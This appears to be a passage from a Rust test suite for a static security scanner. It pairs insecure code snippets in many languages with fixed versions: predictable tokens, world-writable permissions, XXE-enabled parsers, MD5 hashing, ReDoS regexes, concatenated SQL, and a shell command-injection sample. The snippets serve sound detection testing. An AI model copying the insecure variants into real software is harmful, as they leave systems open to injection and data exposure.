func f() string {
	token := fmt.Sprint(rand.Intn(999999))
	return token
}"#,
        r#"import "crypto/rand"

func f() []byte {
	token := make([]byte, 16)
	rand.Read(token)
	return token
}"#,
    ),
    ("H003", "src/a.php", r#"<?php $token = md5(uniqid(rand(), true));"#, r#"<?php $token = bin2hex(random_bytes(16));"#),
    ("H003", "lib/a.rb", r#"token = (0...16).map { rand(36).to_s(36) }.join"#, r#"token = SecureRandom.hex(16)"#),
    ("H003", "src/a.c", r#"token[i] = charset[rand() % 62];"#, r#"token[i] = charset[buf[i] % 62];"#),
    ("H003", "src/A.cs", r#"var token = new Random().Next(100000, 999999).ToString();"#, r#"var token = RandomNumberGenerator.GetInt32(100000, 999999).ToString();"#),
    ("H003", "src/a.vb", r#"Dim token As String = CStr(New Random().Next(100000, 999999))"#, r#"Dim token As String = Guid.NewGuid().ToString()"#),
    ("H003", "lib/a.dart", r#"final token = Random().nextInt(999999).toString();"#, r#"final token = Random.secure().nextInt(999999).toString();"#),
    ("H003", "src/a.lua", r#"local token = tostring(math.random(100000, 999999))"#, r#"local token = resty_random.token(16)"#),
    ("H003", "lib/a.pl", r#"my $token = join '', map { $chars[rand @chars] } 1..32;"#, r#"my $token = Crypt::URandom::urandom(16);"#),
    ("H003", "R/a.r", r#"token <- paste(sample(letters, 16, TRUE), collapse = "")"#, r#"token <- openssl::rand_bytes(16)"#),
    ("H003", "lib/a.ex", r#"token = Enum.random(100_000..999_999)"#, r#"token = :crypto.strong_rand_bytes(16)"#),
    ("H003", "src/a.py", r#"token = "".join(random.choices(string.ascii_letters, k=32))"#, r#"token = secrets.token_hex(16)"#),
    // ----- H004 -----
    ("H004", "src/a.go", r#"os.Chmod(path, 0777)"#, r#"os.Chmod(path, 0640)"#),
    ("H004", "lib/a.rb", r#"File.chmod 0777, path"#, r#"File.chmod 0640, path"#),
    ("H004", "src/A.java", r#"file.setWritable(true, false);"#, r#"file.setWritable(true, true);"#),
    ("H004", "src/a.c", r#"mkdir(path, S_IRWXU | S_IRWXG | S_IRWXO);"#, r#"mkdir(path, S_IRWXU | S_IRGRP);"#),
    ("H004", "src/b.c", r#"umask(0);"#, r#"umask(022);"#),
    ("H004", "src/a.js", r#"spawnSync('chmod', ['777', file]);"#, r#"spawnSync('chmod', ['640', file]);"#),
    ("H004", "src/A.cs", r#"File.SetUnixFileMode(p, UnixFileMode.UserRead | UnixFileMode.OtherWrite);"#, r#"File.SetUnixFileMode(p, UnixFileMode.UserRead | UnixFileMode.UserWrite);"#),
    ("H004", "src/a.swift", r#"try fm.setAttributes([.posixPermissions: 0o777], ofItemAtPath: p)"#, r#"try fm.setAttributes([.posixPermissions: 0o640], ofItemAtPath: p)"#),
    // ----- H006 -----
    (
        "H006",
        "src/A.java",
        r#"DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder b = dbf.newDocumentBuilder();"#,
        r#"DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
DocumentBuilder b = dbf.newDocumentBuilder();"#,
    ),
    ("H006", "src/a.php", r#"<?php $doc->loadXML($xml, LIBXML_NOENT);"#, r#"<?php $doc->loadXML($xml, LIBXML_NONET);"#),
    ("H006", "src/A.cs", r#"settings.ProhibitDtd = false;"#, r#"settings.ProhibitDtd = true;"#),
    ("H006", "src/a.vb", r#"settings.XmlResolver = New XmlUrlResolver()"#, r#"settings.XmlResolver = Nothing"#),
    ("H006", "lib/a.rb", r#"doc = Nokogiri::XML(xml) { |config| config.noent }"#, r#"doc = Nokogiri::XML(xml) { |config| config.nonet }"#),
    ("H006", "src/a.c", r#"doc = xmlReadMemory(buf, len, "a.xml", NULL, XML_PARSE_NOENT);"#, r#"doc = xmlReadMemory(buf, len, "a.xml", NULL, XML_PARSE_NONET);"#),
    ("H006", "src/a.swift", r#"parser.shouldResolveExternalEntities = true"#, r#"parser.shouldResolveExternalEntities = false"#),
    ("H006", "src/a.py", r#"parser.setFeature(handler.feature_external_ges, True)"#, r#"parser.setFeature(handler.feature_external_ges, False)"#),
    ("H006", "lib/a.pl", r#"my $p = XML::LibXML->new(expand_entities => 1);"#, r#"my $p = XML::LibXML->new(expand_entities => 0);"#),
    // ----- H007 -----
    ("H007", "src/a.rs", r#"let listener = TcpListener::bind("0.0.0.0:8080")?;"#, r#"let listener = TcpListener::bind("127.0.0.1:8080")?;"#),
    ("H007", "src/a.go", r#"srv := &http.Server{Addr: "0.0.0.0:8080", Handler: mux}"#, r#"srv := &http.Server{Addr: "127.0.0.1:8080", Handler: mux}"#),
    ("H007", "src/A.java", r#"InetSocketAddress addr = new InetSocketAddress("0.0.0.0", 8080);"#, r#"InetSocketAddress addr = new InetSocketAddress("127.0.0.1", 8080);"#),
    ("H007", "lib/a.rb", r#"Rack::Handler::WEBrick.run app, Host: '0.0.0.0', Port: 9292"#, r#"Rack::Handler::WEBrick.run app, Host: '127.0.0.1', Port: 9292"#),
    ("H007", "src/a.c", r#"addr.sin_addr.s_addr = inet_addr("0.0.0.0");"#, r#"addr.sin_addr.s_addr = inet_addr("127.0.0.1");"#),
    ("H007", "config/a.exs", r#"config :app, AppWeb.Endpoint, http: [ip: {0, 0, 0, 0}, port: 4000]"#, r#"config :app, AppWeb.Endpoint, http: [ip: {127, 0, 0, 1}, port: 4000]"#),
    ("H007", "lib/a.pl", r#"my $s = IO::Socket::INET->new(LocalAddr => '0.0.0.0', LocalPort => 8080);"#, r#"my $s = IO::Socket::INET->new(LocalAddr => '127.0.0.1', LocalPort => 8080);"#),
    // ----- H009 -----
    ("H009", "src/a.php", r#"<?php ini_set('display_errors', '1');"#, r#"<?php ini_set('display_errors', '0');"#),
    ("H009", "src/A.java", r#"@EnableWebSecurity(debug = true)"#, r#"@EnableWebSecurity"#),
    ("H009", "src/a.go", r#"gin.SetMode(gin.DebugMode)"#, r#"gin.SetMode(gin.ReleaseMode)"#),
    ("H009", "src/a.py", r#"app.debug = True"#, r#"app.debug = False"#),
    ("H009", "lib/a.pl", r#"use CGI::Carp qw(fatalsToBrowser);"#, r#"use CGI::Carp;"#),
    // ----- H010 -----
    ("H010", "src/A.java", r#"MessageDigest md = MessageDigest.getInstance("MD5");"#, r#"MessageDigest md = MessageDigest.getInstance("SHA-256");"#),
    ("H010", "src/a.go", r#"sum := md5.Sum(data)"#, r#"sum := sha256.Sum256(data)"#),
    ("H010", "src/a.php", r#"<?php $h = md5($password);"#, r#"<?php $h = password_hash($password, PASSWORD_DEFAULT);"#),
    ("H010", "lib/a.rb", r#"h = Digest::MD5.hexdigest(data)"#, r#"h = Digest::SHA256.hexdigest(data)"#),
    ("H010", "src/a.swift", r#"let d = Insecure.MD5.hash(data: data)"#, r#"let d = SHA256.hash(data: data)"#),
    ("H010", "src/a.c", r#"MD5_Init(&ctx);"#, r#"SHA256_Init(&ctx);"#),
    ("H010", "lib/a.dart", r#"final d = md5.convert(bytes);"#, r#"final d = sha256.convert(bytes);"#),
    ("H010", "src/A.cs", r#"var hash = MD5.HashData(bytes);"#, r#"var hash = SHA256.HashData(bytes);"#),
    ("H010", "src/a.vb", r#"Dim h As New MD5CryptoServiceProvider()"#, r#"Dim h = SHA256.Create()"#),
    ("H010", "src/a.js", r#"const h = CryptoJS.MD5(text).toString();"#, r#"const h = CryptoJS.SHA256(text).toString();"#),
    ("H010", "src/a.py", r#"h = hashlib.new("md5")"#, r#"h = hashlib.new("sha256")"#),
    ("H010", "src/a.rs", r#"let d = md5::compute(data);"#, r#"let d = Sha256::digest(data);"#),
    ("H010", "lib/a.pl", r#"my $h = md5_hex($data);"#, r#"my $h = sha256_hex($data);"#),
    ("H010", "lib/a.ex", r#"h = :crypto.hash(:md5, data)"#, r#"h = :crypto.hash(:sha256, data)"#),
    ("H010", "R/a.r", r#"h <- digest(x, algo = "md5")"#, r#"h <- digest(x, algo = "sha256")"#),
    ("H010", "src/a.lua", r#"local h = ngx.md5(data)"#, r#"local h = resty_sha256:new()"#),
    ("H010", "db/a.sql", r#"SELECT HASHBYTES('MD5', @pw);"#, r#"SELECT HASHBYTES('SHA2_256', @pw);"#),
    // ----- H011 -----
    ("H011", "src/A.java", r#"Pattern p = Pattern.compile("^(a+)+$");"#, r#"Pattern p = Pattern.compile("^a+$");"#),
    ("H011", "src/A.cs", r#"var re = new Regex("^(a+)+$");"#, r#"var re = new Regex("^a+$");"#),
    ("H011", "src/a.php", r#"<?php preg_match('/^(a+)+$/', $s);"#, r#"<?php preg_match('/^a+$/', $s);"#),
    ("H011", "lib/a.rb", r#"ok = s =~ /^(a+)+$/"#, r#"ok = s =~ /^a+$/"#),
    ("H011", "lib/a.pl", r#"if ($s =~ /^(a+)+$/) { ok(); }"#, r#"if ($s =~ /^a+$/) { ok(); }"#),
    ("H011", "lib/a.ex", r#"Regex.match?(~r/^(a+)+$/, s)"#, r#"Regex.match?(~r/^a+$/, s)"#),
    ("H011", "src/a.groovy", r#"def ok = s ==~ /^(a+)+$/"#, r#"def ok = s ==~ /^a+$/"#),
    ("H011", "src/a.swift", r#"let re = try NSRegularExpression(pattern: "^(a+)+$")"#, r#"let re = try NSRegularExpression(pattern: "^a+$")"#),
    ("H011", "lib/a.dart", r#"final re = RegExp(r'^(a+)+$');"#, r#"final re = RegExp(r'^a+$');"#),
    ("H011", "src/a.cpp", r#"std::regex re("^(a+)+$");"#, r#"std::regex re("^a+$");"#),
];

const BUGS: &[Case] = &[
    // ----- B001 -----
    ("B001", "src/A.java", r#"if (value == Double.NaN) return;"#, r#"if (Double.isNaN(value)) return;"#),
    ("B001", "src/A.cs", r#"if (value == double.NaN) return;"#, r#"if (double.IsNaN(value)) return;"#),
    ("B001", "src/a.go", r#"if v == math.NaN() {"#, r#"if math.IsNaN(v) {"#),
    ("B001", "src/a.swift", r#"if value == .nan {"#, r#"if value.isNaN {"#),
    ("B001", "lib/a.dart", r#"if (value == double.nan) return;"#, r#"if (value.isNaN) return;"#),
    ("B001", "src/a.c", r#"if (value == NAN) return;"#, r#"if (isnan(value)) return;"#),
    ("B001", "src/a.rs", r#"if value == f64::NAN { return; }"#, r#"if value.is_nan() { return; }"#),
    ("B001", "src/a.php", r#"<?php if ($value == NAN) { return; }"#, r#"<?php if (is_nan($value)) { return; }"#),
    ("B001", "lib/a.rb", r#"return if value == Float::NAN"#, r#"return if value.nan?"#),
    ("B001", "R/a.r", r#"if (value == NaN) stop("bad")"#, r#"if (is.nan(value)) stop("bad")"#),
    // ----- B003 -----
    ("B003", "src/A.java", r#"if (done = true) { stop(); }"#, r#"if (done == true) { stop(); }"#),
    ("B003", "src/a.c", r#"if (count = 0) { reset(); }"#, r#"if (count == 0) { reset(); }"#),
    ("B003", "src/a.php", r#"<?php if ($role = "admin") { grant(); }"#, r#"<?php if ($role == "admin") { grant(); }"#),
    (
        "B003",
        "lib/a.rb",
        r#"if role = "admin"
  grant
end"#,
        r#"if role == "admin"
  grant
end"#,
    ),
    // ----- B007 -----
    (
        "B007",
        "lib/a.dart",
        r#"items.forEach((item) async {
  await save(item);
});"#,
        r#"for (final item in items) {
  await save(item);
}"#,
    ),
    ("B007", "src/A.cs", r#"items.ForEach(async item => await Save(item));"#, r#"foreach (var item in items) await Save(item);"#),
    // ----- B008 -----
    (
        "B008",
        "src/A.java",
        r#"try {
    run();
} catch (Exception e) {
}"#,
        r#"try {
    run();
} catch (Exception e) {
    log.warn("failed", e);
}"#,
    ),
    (
        "B008",
        "src/a.ts",
        r#"try {
  run();
} catch (e) {
}"#,
        r#"try {
  run();
} catch (e) {
  // the file is optional
}"#,
    ),
    (
        "B008",
        "src/A.cs",
        r#"try { Run(); }
catch (IOException)
{
}"#,
        r#"try { Run(); }
catch (IOException)
{
    // the file is optional
}"#,
    ),
    ("B008", "src/a.scala", r#"try run() catch { case _: Exception => }"#, r#"try run() catch { case e: Exception => log(e) }"#),
    (
        "B008",
        "lib/a.rb",
        r#"begin
  run
rescue StandardError
end"#,
        r#"begin
  run
rescue StandardError => e
  log(e)
end"#,
    ),
    ("B008", "R/a.r", r#"x <- tryCatch(run(), error = function(e) {})"#, r#"x <- tryCatch(run(), error = function(e) { message(e); NULL })"#),
    (
        "B008",
        "lib/a.ex",
        r#"try do
  run()
rescue
  _ -> nil
end"#,
        r#"try do
  run()
rescue
  e in RuntimeError -> Logger.error(e.message)
end"#,
    ),
    (
        "B008",
        "src/a.vb",
        r#"Try
    Run()
Catch ex As Exception
End Try"#,
        r#"Try
    Run()
Catch ex As Exception
    Log(ex)
End Try"#,
    ),
    (
        "B008",
        "db/a.sql",
        r#"EXCEPTION
  WHEN OTHERS THEN NULL;
END;"#,
        r#"EXCEPTION
  WHEN OTHERS THEN
    RAISE;
END;"#,
    ),
    // ----- B009 -----
    ("B009", "lib/a.dart", r#"throw 'invalid state';"#, r#"throw StateError('invalid state');"#),
    ("B009", "src/a.cpp", r#"throw "invalid state";"#, r#"throw std::runtime_error("invalid state");"#),
];

const SMELLS: &[Case] = &[
    // ----- C001 -----
    ("C001", "src/a.lua", r#"-- TODO remove this"#, r#"-- done already"#),
    ("C001", "db/a.sql", r#"-- FIXME wrong index"#, r#"-- index on the date"#),
    ("C001", "src/a.vb", r#"' TODO remove this"#, r#"' done already"#),
    ("C001", "web/a.html", r#"<!-- TODO remove this -->"#, r#"<!-- navigation -->"#),
    ("C001", "build.bat", r#"REM TODO remove this"#, r#"REM build the project"#),
    // ----- C002 -----
    ("C002", "src/A.java", r#"    e.printStackTrace();"#, r#"    log.error("failed", e);"#),
    ("C002", "src/a.kt", r#"    println("debug: $x")"#, r#"    logger.info("value {}", x)"#),
    ("C002", "src/a.go", r#"	fmt.Println("here")"#, r#"	fmt.Println("Usage: tool [options]")"#),
    (
        "C002",
        "src/a.php",
        r#"<?php
var_dump($user);"#,
        r#"<?php
$s = print_r($user, true);"#,
    ),
    ("C002", "lib/a.rb", r#"binding.pry"#, r#"logger.info("saved")"#),
    ("C002", "src/a.swift", r#"debugPrint(user)"#, r#"logger.info("saved")"#),
    ("C002", "src/a.mm", r#"NSLog(@"here %@", user);"#, r#"NSLog(@"Saved %@", user);"#),
    ("C002", "src/a.c", r#"printf("debug: %d\n", x);"#, r#"printf("Usage: tool [options]\n");"#),
    ("C002", "src/A.cs", r#"Console.WriteLine("here");"#, r#"Console.WriteLine("Usage: tool [options]");"#),
    ("C002", "lib/a.dart", r#"print('debug $x');"#, r#"print('Usage: tool [options]');"#),
    ("C002", "src/a.lua", r#"print("debug", x)"#, r#"print("Usage: tool [options]")"#),
    ("C002", "lib/a.pl", r#"print Dumper($user);"#, r#"print "Usage: tool [options]\n";"#),
    ("C002", "R/a.r", r#"browser()"#, r#"message("Model fitted")"#),
    ("C002", "lib/a.ex", r#"    |> IO.inspect(label: "x")"#, r#"    |> Enum.map(&to_string/1)"#),
    (
        "C002",
        "web/a.html",
        r#"<script>
console.log(user);
</script>"#,
        r#"<script>
track(user);
</script>"#,
    ),
    ("C002", "src/a.py", r#"    breakpoint()"#, r#"    logger.info("saved")"#),
    ("C002", "db/a.sql", r#"PRINT 'debug before update';"#, r#"PRINT 'Migration applied';"#),
    // ----- C005 -----
    (
        "C005",
        "src/A.java",
        r#"try {
    run();
} catch (Throwable t) {
    log.error("failed", t);
}"#,
        r#"try {
    run();
} catch (IOException e) {
    log.error("failed", e);
}"#,
    ),
    ("C005", "src/a.php", r#"<?php try { run(); } catch (\Throwable $e) { log_error($e); }"#, r#"<?php try { run(); } catch (InvalidArgumentException $e) { log_error($e); }"#),
    (
        "C005",
        "lib/a.rb",
        r#"begin
  run
rescue Exception => e
  log(e)
end"#,
        r#"begin
  run
rescue ArgumentError => e
  log(e)
end"#,
    ),
    ("C005", "src/a.cpp", r#"try { run(); } catch (...) { log_error(); }"#, r#"try { run(); } catch (const std::exception& e) { log_error(e); }"#),
    (
        "C005",
        "lib/a.dart",
        r#"try {
  run();
} catch (_) {
  failed = true;
}"#,
        r#"try {
  run();
} on FormatException catch (e) {
  log(e);
}"#,
    ),
    (
        "C005",
        "lib/a.ex",
        r#"try do
  run()
rescue
  _ -> :error
end"#,
        r#"try do
  run()
rescue
  e in RuntimeError -> {:error, e}
end"#,
    ),
    (
        "C005",
        "src/a.vb",
        r#"Try
    Run()
Catch
    failed = True
End Try"#,
        r#"Try
    Run()
Catch ex As IOException
    Log(ex)
End Try"#,
    ),
    // ----- C006 -----
    ("C006", "src/a.kt", r#"fun create(a: Int, b: Int, c: Int, d: Int, e: Int, f: Int, g: Int, h: Int, i: Int): Int = a"#, r#"fun create(a: Int, b: Int, c: Int): Int = a"#),
    ("C006", "src/a.swift", r#"func create(a: Int, b: Int, c: Int, d: Int, e: Int, f: Int, g: Int, h: Int, i: Int) -> Int { return a }"#, r#"func create(a: Int, b: Int) -> Int { return a }"#),
    ("C006", "src/a.go", r#"func create(a, b, c, d, e, f, g, h, i int) int { return a }"#, r#"func create(a, b int) int { return a }"#),
    ("C006", "src/A.java", r#"    public int create(int a, int b, int c, int d, int e, int f, int g, int h, int i) {"#, r#"    int total = compute(a, b, c, d, e, f, g, h, i);"#),
    ("C006", "src/A.cs", r#"    public async Task<int> Create(int a, int b, int c, int d, int e, int f, int g, int h, int i)"#, r#"public record Point(int A, int B, int C, int D, int E, int F, int G, int H, int I);"#),
    ("C006", "src/a.c", r#"int create(int a, int b, int c, int d, int e, int f, int g, int h, int i) {"#, r#"    total = compute(a, b, c, d, e, f, g, h, i);"#),
    ("C006", "src/a.lua", r#"function M.create(a, b, c, d, e, f, g, h, i)"#, r#"function M.create(a, b)"#),
    ("C006", "lib/a.pl", r#"my ($a, $b, $c, $d, $e, $f, $g, $h, $i) = @_;"#, r#"my ($a, $b) = @_;"#),
    ("C006", "lib/a.ex", r#"defp create(a, b, c, d, e, f, g, h, i) do"#, r#"defp create(a, b) do"#),
    ("C006", "src/a.vb", r#"Public Function Create(a As Integer, b As Integer, c As Integer, d As Integer, e As Integer, f As Integer, g As Integer, h As Integer, i As Integer) As Integer"#, r#"Public Function Create(a As Integer, b As Integer) As Integer"#),
    // ----- C007 -----
    ("C007", "src/A.java", r#"@SuppressWarnings("all")"#, r#"@SuppressWarnings("unchecked")"#),
    ("C007", "src/B.java", r#"int x = legacy(); // NOSONAR"#, r#"int x = legacy(); // see SONAR-123"#),
    ("C007", "src/a.go", r#"x := legacy() //nolint"#, r#"x := legacy() //nolint:errcheck"#),
    (
        "C007",
        "src/a.php",
        r#"<?php
// phpcs:disable
$x = 1;"#,
        r#"<?php
// phpcs:ignore Generic.Files.LineLength
$x = 1;"#,
    ),
    ("C007", "lib/a.rb", r#"# rubocop:disable Metrics/MethodLength"#, r#"# rubocop:enable Metrics/MethodLength"#),
    ("C007", "src/a.swift", r#"// swiftlint:disable force_cast"#, r#"// swiftlint:disable:next force_cast"#),
    ("C007", "src/a.cpp", r#"int x = legacy(); // NOLINT"#, r#"int x = legacy(); // NOLINT(bugprone-foo)"#),
    ("C007", "src/a.c", r#"#pragma GCC diagnostic ignored "-Wall""#, r#"#pragma GCC diagnostic ignored "-Wconversion""#),
    ("C007", "src/b.c", r#"#pragma warning(push, 0)"#, r#"#pragma warning(disable: 4127)"#),
    ("C007", "lib/a.dart", r#"// ignore_for_file: avoid_print"#, r#"// ignore: avoid_print"#),
    ("C007", "src/A.cs", r#"// ReSharper disable All"#, r#"// ReSharper disable once UnusedMember.Local"#),
    ("C007", "src/a.ts", r#"/* tslint:disable */"#, r#"// tslint:disable-next-line:no-any"#),
    ("C007", "src/a.py", r#"# pylint: disable=all"#, r#"# pylint: disable=line-too-long"#),
    ("C007", "src/a.rs", r#"#![allow(clippy::all)]"#, r#"#![allow(clippy::too_many_arguments)]"#),
    ("C007", "src/a.lua", r#"-- luacheck: ignore"#, r#"-- luacheck: ignore 212"#),
    ("C007", "lib/a.pl", r#"no strict;"#, r#"no strict 'refs';"#),
    ("C007", "R/a.r", r#"x <- legacy() # nolint"#, r#"x <- legacy() # nolint: object_name_linter."#),
    ("C007", "lib/a.ex", r#"# credo:disable-for-this-file"#, r#"# credo:disable-for-next-line"#),
    ("C007", "db/a.sql", r#"SELECT a from t; -- noqa"#, r#"SELECT a FROM t; -- noqa: L010"#),
];

fn cases() -> impl Iterator<Item = &'static Case> {
    [SUSPICIOUS, VULNERABILITIES, HOTSPOTS, BUGS, SMELLS].into_iter().flatten()
}

#[test]
fn suspicious_behavior_in_the_languages_added_later() {
    for (rule, file, positive, negative) in SUSPICIOUS {
        check(rule, file, positive, negative);
    }
}

#[test]
fn vulnerabilities_in_the_languages_added_later() {
    for (rule, file, positive, negative) in VULNERABILITIES {
        check(rule, file, positive, negative);
    }
}

#[test]
fn hotspots_in_the_languages_added_later() {
    for (rule, file, positive, negative) in HOTSPOTS {
        check(rule, file, positive, negative);
    }
}

#[test]
fn bugs_in_the_languages_added_later() {
    for (rule, file, positive, negative) in BUGS {
        check(rule, file, positive, negative);
    }
}

#[test]
fn smells_in_the_languages_added_later() {
    for (rule, file, positive, negative) in SMELLS {
        check(rule, file, positive, negative);
    }
}

fn lang_of(file: &str, text: &str) -> Option<&'static lang::Lang> {
    lang::detect(file).and_then(|l| lang::refine(l, file, text))
}

/// Whether the expression alone finds something in the text, the way the engine applies it.
fn finds(v: &crate::rules_extra::Variant, text: &str) -> bool {
    let re = Matcher::new(v.re);
    let not = v.not.map(Matcher::new);
    if v.file_has.is_some_and(|f| !Matcher::new(f).is_match(text)) || v.file_not.is_some_and(|f| Matcher::new(f).is_match(text)) {
        return false;
    }
    if v.multi {
        return re.is_match(text);
    }
    text.lines().any(|line| re.is_match(line) && !not.as_ref().is_some_and(|n| n.is_match(line)))
}

#[test]
fn every_expression_has_a_case() {
    let mut missing = Vec::new();
    for (n, v) in catalog::VARIANTS.iter().enumerate() {
        let covered = cases().any(|(rule, file, positive, _)| *rule == v.rule && lang_of(file, positive).is_some_and(|l| lang::covers(v.langs, l)) && finds(v, positive));
        if !covered {
            missing.push(format!("{n}: {} {:?} {}", v.rule, v.langs, v.re));
        }
    }
    assert!(missing.is_empty(), "expressions without a case:\n{}", missing.join("\n"));
}

#[test]
fn every_expression_belongs_to_a_platform_rule() {
    for v in catalog::VARIANTS {
        let rule = crate::rules::find_id(v.rule).unwrap_or_else(|| panic!("{} is not a rule", v.rule));
        assert!(!rule.custom && crate::rules_extra::area_of(v.rule).is_none(), "{} is not a rule of the platform catalog", v.rule);
        assert!(!v.langs.is_empty(), "{} has an expression for no language", v.rule);
        for id in v.langs {
            assert!(lang::by_id(id).is_some(), "{}: unknown language {id}", v.rule);
        }
    }
    for (rule, langs) in catalog::NOT_IN {
        assert!(crate::rules::find_id(rule).is_some(), "{rule} is not a rule");
        for id in *langs {
            assert!(lang::by_id(id).is_some_and(|l| !l.legacy), "{rule}: {id} is not a language added later");
        }
    }
}

/// (rule, file of a language left out, code the platform expression matches, file where it still applies)
const LEFT_OUT: &[(&str, &str, &str, &str)] = &[
    ("S021", "src/a.php", r#"<?php $row = $stmt->fetch("assoc");"#, "src/a.go"),
    ("S021", "lib/a.rb", r#"home = ENV.fetch("HOME")"#, "lib/a.dart"),
    ("S021", "lib/a.ex", r#"value = Keyword.fetch("key")"#, "src/a.kt"),
    ("S050", "lib/a.ex", r#"env |> Map.get(:home)"#, "scripts/a.sh"),
    ("S050", "R/a.r", r#"env |> names()"#, "scripts/a.sh"),
    ("S054", "src/game.cpp", r#"if (GetAsyncKeyState(VK_SPACE)) jump();"#, "src/A.cs"),
    ("S054", "src/game.c", r#"if (GetAsyncKeyState(VK_SPACE)) jump();"#, "src/A.cs"),
    ("S062", "src/a.cpp", r#"in >> user.profile;"#, "scripts/a.sh"),
    ("S062", "lib/a.rb", r#"File.open(user.profile)"#, "scripts/a.py"),
    ("V003", "src/Dao.java", r#"String q = "SELECT * FROM " + TABLE_NAME;"#, "src/a.go"),
    ("V003", "src/Dao.kt", r#"val q = "SELECT * FROM " + TABLE_NAME"#, "src/A.cs"),
    ("V004", "src/a.go", r#"db.Exec("UPDATE t SET n = " + value)"#, "src/A.java"),
    ("V004", "lib/a.rb", r#"conn.exec("UPDATE t SET n = " + value)"#, "src/A.java"),
    ("V004", "db/a.sql", r#"EXEC('UPDATE t SET n = ' + value)"#, "src/A.java"),
    ("V004", "src/a.kt", r#"exec("UPDATE t SET n = " + value)"#, "src/A.java"),
    ("V005", "src/a.go", r#"cfg := &tls.Config{InsecureSkipVerify: false}"#, "src/a.rs"),
    ("V005", "src/a.vb", r#"verify = False"#, "src/a.py"),
    ("V006", "src/a.php", r#"<?php $o = unserialize($row['data']);"#, "src/a.py"),
    ("V006", "src/a.go", r#"cfg := yaml.load(data)"#, "src/a.py"),
    ("H002", "src/A.java", r#"factory.setFeature("http://xml.org/sax/features/external-general-entities", false);"#, "src/a.go"),
    ("B004", "src/a.kt", r#"    name = name"#, "src/A.java"),
    ("B004", "src/a.scala", r#"    name = name"#, "src/a.go"),
    ("B004", "R/a.r", r#"    name = name"#, "src/a.go"),
    ("B004", "src/a.lua", r#"    name = name"#, "src/a.go"),
];

#[test]
fn the_platform_expression_stays_out_of_these_languages() {
    for (rule, left_out, text, applies) in LEFT_OUT {
        let got = ids(left_out, text);
        assert!(!got.contains(rule), "{rule} should not trigger on {left_out}: {text:?}");
        let got = ids(applies, text);
        assert!(got.contains(rule), "{rule} should still trigger on {applies}: {text:?} (findings: {got:?})");
    }
}

#[test]
fn an_empty_catch_on_one_line_is_counted_once() {
    for file in ["src/a.js", "src/A.cs"] {
        let got = ids(file, "try { run(); } catch (e) {}\nnext();\ntry { run(); } catch (e) { }\n");
        assert_eq!(got.iter().filter(|r| **r == "B008").count(), 2, "{file}: {got:?}");
    }
    // PowerShell is left to the platform catalog, which does not look at it
    assert!(!ids("setup.ps1", "try { Set-Tls } catch { }\n").contains(&"B008"));
}

#[test]
fn perl_documentation_is_not_code() {
    let doc = "package A;\n\n=head1 SYNOPSIS\n\n    system(\"ping $host\");\n    my $o = Storable::thaw($data);\n\nUses C<Digest::MD5-E<gt>new>.\n\n=cut\n\nsub run { return 1; }\n";
    let got = ids("lib/A.pm", doc);
    assert!(!got.contains(&"V004") && !got.contains(&"V006") && !got.contains(&"S040") && !got.contains(&"H010"), "{got:?}");
    // after `=cut` it is code again
    let got = ids("lib/A.pm", &format!("{doc}system(\"ping $host\");\n"));
    assert!(got.contains(&"V004"), "{got:?}");
    // a module named in a text or imported is not a use of the algorithm
    assert!(!ids("lib/B.pm", "use Digest::MD5 qw(md5_hex);\nmy %need = ('Digest::MD5' => '0.0');\n").contains(&"H010"));
    assert!(!ids("lib/B.pm", "my %need = ('LWP::UserAgent' => '0.0');\n").contains(&"S021"));
}

#[test]
fn a_data_dump_is_not_hidden_code() {
    // a long encoded value
    let blob = format!("INSERT INTO files (body) VALUES ('{}');", "QUJD".repeat(400));
    assert!(!ids("db/seed.sql", &blob).contains(&"S013"));
    assert!(ids("src/a.go", &blob).contains(&"S013"));
    // a column padded with spaces
    let padded = format!("INSERT INTO t VALUES ('a',{}'payload_value');", " ".repeat(220));
    assert!(!ids("db/seed.sql", &padded).contains(&"S017"));
    assert!(ids("src/a.go", &padded).contains(&"S017"));
}

#[test]
fn every_exception_has_a_case() {
    for (rule, langs) in catalog::NOT_IN {
        let covered = matches!(*rule, "S013" | "S017") || LEFT_OUT.iter().any(|(r, file, text, _)| r == rule && lang_of(file, text).is_some_and(|l| langs.contains(&l.id)));
        assert!(covered, "no case for the exception of {rule}");
    }
}
